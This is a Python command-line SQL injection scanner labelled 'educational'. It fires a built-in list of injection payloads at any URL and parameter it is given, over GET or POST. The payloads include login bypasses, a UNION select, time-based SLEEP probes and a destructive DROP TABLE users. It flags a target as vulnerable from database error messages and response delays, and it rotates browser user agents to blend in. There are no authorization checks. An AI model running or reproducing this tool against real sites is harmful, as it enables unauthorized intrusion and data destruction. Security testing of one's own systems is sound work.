import requests
import sys
import urllib.parse
import time
import argparse
import logging
import json
import concurrent.futures
from random import choice

# Configure logging
logging.basicConfig(level=logging.INFO, format='%(asctime)s - %(levelname)s - %(message)s')

# List of common SQL injection payloads with types
SQL_PAYLOADS = [
    {"type": "error", "payload": "' OR 1=1--"},
    {"type": "error", "payload": "' OR '1'='1"},
    {"type": "error", "payload": "' OR ''=''"},
    {"type": "error", "payload": "' OR 1=1-- -"},
    {"type": "error", "payload": "'; DROP TABLE users--"},
    {"type": "error", "payload": "' OR 1=1#"},
    {"type": "error", "payload": "' OR 1=1/*"},
    {"type": "error", "payload": "' UNION SELECT null, null--"},
    {"type": "error", "payload": "admin'--"},
    {"type": "error", "payload": "admin' #"},
    {"type": "boolean", "payload": "' AND 1=1 --", "expected": True},
    {"type": "boolean", "payload": "' AND 1=2 --", "expected": False},
    {"type": "time", "payload": "' AND (SELECT 1 FROM (SELECT(SLEEP(3)))a)--", "delay": 3},
]

# Common SQL error messages
SQL_ERRORS = [
    "SQL syntax", "MySQL", "SQLServer", "PostgreSQL", "Oracle", "database error",
    "you have an error in your SQL syntax", "Warning: mysql_fetch", "Unclosed quotation mark",
    "quoted string not properly terminated", "ODBC SQL Server Driver", "SQLite3::SQLException"
]

USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/115.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.5 Safari/605.1.15",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:109.0) Gecko/20100101 Firefox/114.0"
]

def test_payload(url, param, method, data, payload_obj, timeout):
    headers = {
        'User-Agent': choice(USER_AGENTS),
        'Content-Type': 'application/x-www-form-urlencoded'
    }
    
    p_type = payload_obj["type"]
    payload = payload_obj["payload"]
    result = {"payload": payload, "type": p_type, "vulnerable": False, "details": ""}

    try:
        if method == "GET":
            # Parse URL and inject parameter
            parsed_url = urllib.parse.urlparse(url)
            query_params = urllib.parse.parse_qs(parsed_url.query, keep_blank_values=True)
            
            if param in query_params:
                test_params = query_params.copy()
                test_params[param] = [val + payload for val in query_params[param]]
                encoded_query = urllib.parse.urlencode(test_params, doseq=True)
                target_url = urllib.parse.urlunparse((
                    parsed_url.scheme, parsed_url.netloc, parsed_url.path,
                    parsed_url.params, encoded_query, parsed_url.fragment
                ))
            else:
                # Append or set parameter
                separator = "&" if parsed_url.query else "?"
                target_url = f"{url}{separator}{param}={urllib.parse.quote(payload)}"

            start_time = time.time()
            response = requests.get(target_url, headers=headers, timeout=timeout)
            elapsed = time.time() - start_time

        elif method == "POST":
            post_data = dict(urllib.parse.parse_qsl(data)) if data else {}
            if param in post_data:
                post_data[param] += payload
            else:
                post_data[param] = payload

            start_time = time.time()
            response = requests.post(url, data=post_data, headers=headers, timeout=timeout)
            elapsed = time.time() - start_time

        # Analysis based on payload type
        if p_type == "error":
            for error in SQL_ERRORS:
                if error.lower() in response.text.lower():
                    result["vulnerable"] = True
                    result["details"] = f"Triggered SQL error signature: '{error}'"
                    break
        elif p_type == "time":
            if elapsed >= (payload_obj.get("delay", 3) - 0.5):
                result["vulnerable"] = True
                result["details"] = f"Response delayed by {elapsed:.2f}s (Time-based blind SQLi)"

    except requests.exceptions.Timeout:
        if p_type == "time":
            result["vulnerable"] = True
            result["details"] = f"Request timed out, indicating potential time-based delay."
    except requests.exceptions.RequestException as e:
        result["error"] = str(e)

    return result

def run_scanner(url, param, method, data, timeout, delay, output_file):
    logging.info(f"Starting SQL Injection scan on {url} (Parameter: '{param}', Method: {method})")
    vulnerabilities = []

    with concurrent.futures.ThreadPoolExecutor(max_workers=5) as executor:
        futures = {
            executor.submit(test_payload, url, param, method, data, p, timeout): p 
            for p in SQL_PAYLOADS
        }

        for future in concurrent.futures.as_completed(futures):
            res = future.result()
            if res.get("vulnerable"):
                logging.warning(f"VULNERABLE Found! Payload: {res['payload']} | {res['details']}")
                vulnerabilities.append(res)
            else:
                logging.info(f"Tested payload: {res['payload']} - Safe")
            time.sleep(delay)

    report = {
        "target": url,
        "parameter": param,
        "method": method,
        "vulnerabilities_detected": len(vulnerabilities),
        "results": vulnerabilities
    }

    if output_file:
        try:
            with open(output_file, 'w', encoding='utf-8') as f:
                json.dump(report, f, indent=4)
            logging.info(f"Scan report saved to {output_file}")
        except Exception as e:
            logging.error(f"Failed to save report: {e}")

    if vulnerabilities:
        logging.warning(f"Scan completed. Total vulnerabilities found: {len(vulnerabilities)}")
    else:
        logging.info("Scan completed. No vulnerabilities detected.")

def main():
    parser = argparse.ArgumentParser(description="Advanced Educational SQL Injection Testing Tool")
    parser.add_argument("url", help="The target URL to test")
    parser.add_argument("-p", "--param", default="id", help="Target parameter name to inject (default: 'id')")
    parser.add_argument("-m", "--method", choices=["GET", "POST"], default="GET", help="HTTP Method (default: GET)")
    parser.add_argument("-data", "--post-data", default="", help="POST data string (e.g. 'user=test&pass=123') if method is POST")
    parser.add_argument("-t", "--timeout", type=int, default=7, help="Request timeout in seconds")
    parser.add_argument("-d", "--delay", type=float, default=0.2, help="Delay between requests in seconds")
    parser.add_argument("-o", "--output", help="Save report to JSON file")
    
    args = parser.parse_args()
    run_scanner(args.url, args.param, args.method, args.post_data, args.timeout, args.delay, args.output)

if __name__ == "__main__":
    main()
